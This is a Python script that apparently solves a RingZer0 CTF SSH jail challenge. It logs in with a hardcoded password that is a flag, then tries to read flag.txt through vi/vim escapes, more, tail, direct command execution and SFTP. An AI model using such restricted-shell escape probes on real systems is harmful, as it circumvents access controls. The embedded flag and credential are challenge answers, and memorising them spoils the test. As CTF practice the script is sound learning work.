#!/usr/bin/env python3
import os
import re
import sys
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10221
USER = "level4"
PASSWORD = "FLAG-s9wXyc9WKx1X6N9G68fCR0M78sx09D3j"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.25
        time.sleep(0.05)
    return "".join(chunks)


def connect():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    return client


def interactive_probe(nonce):
    client = connect()
    chan = client.invoke_shell(term="xterm", width=180, height=60)
    transcript = [f"NONCE={nonce}\n", read_some(chan, 2.0)]
    payloads = ["vi flag.txt", "\x1b:q!\n", "vim flag.txt", "\x1b:q!\n", "more flag.txt", "tail flag.txt"]
    for payload in payloads:
        transcript.append(f"\n$ {payload!r}\n")
        if payload.endswith("\n"):
            chan.send(payload)
            transcript.append(read_some(chan, 1.2))
        else:
            chan.send(payload + "\n")
            transcript.append(read_some(chan, 2.0))
    chan.close()
    client.close()
    return "".join(transcript)


def exec_probe():
    outputs = []
    for cmd in ["cat flag.txt", "python3 -c print(1)", "tail flag.txt", "pwd"]:
        client = connect()
        try:
            stdin, stdout, stderr = client.exec_command(cmd, timeout=8)
            out = stdout.read().decode("utf-8", "replace")
            err = stderr.read().decode("utf-8", "replace")
            outputs.append(f"\n===== EXEC {cmd!r} =====\nSTDOUT:\n{out}\nSTDERR:\n{err}\n")
        except Exception as exc:
            outputs.append(f"\n===== EXEC {cmd!r} EXC =====\n{exc!r}\n")
        finally:
            client.close()
    return "".join(outputs)


def sftp_probe():
    client = connect()
    try:
        sftp = client.open_sftp()
        data = sftp.open("flag.txt").read().decode("utf-8", "replace")
        sftp.close()
        return f"\n===== SFTP =====\n{data!r}\n"
    except Exception as exc:
        return f"\n===== SFTP EXC =====\n{exc!r}\n"
    finally:
        client.close()


def main():
    nonce = os.environ.get("VERIFY_NONCE", "NO_NONCE")
    text = interactive_probe(nonce) + exec_probe() + sftp_probe()
    sys.stdout.write(text)
    flags = FLAG_RE.findall(text)
    if flags:
        print(f"LEVEL4_FLAG={flags[-1]}")
        print(f"NONCE_ECHO={nonce}")
        return 0
    print("NO_FLAG")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
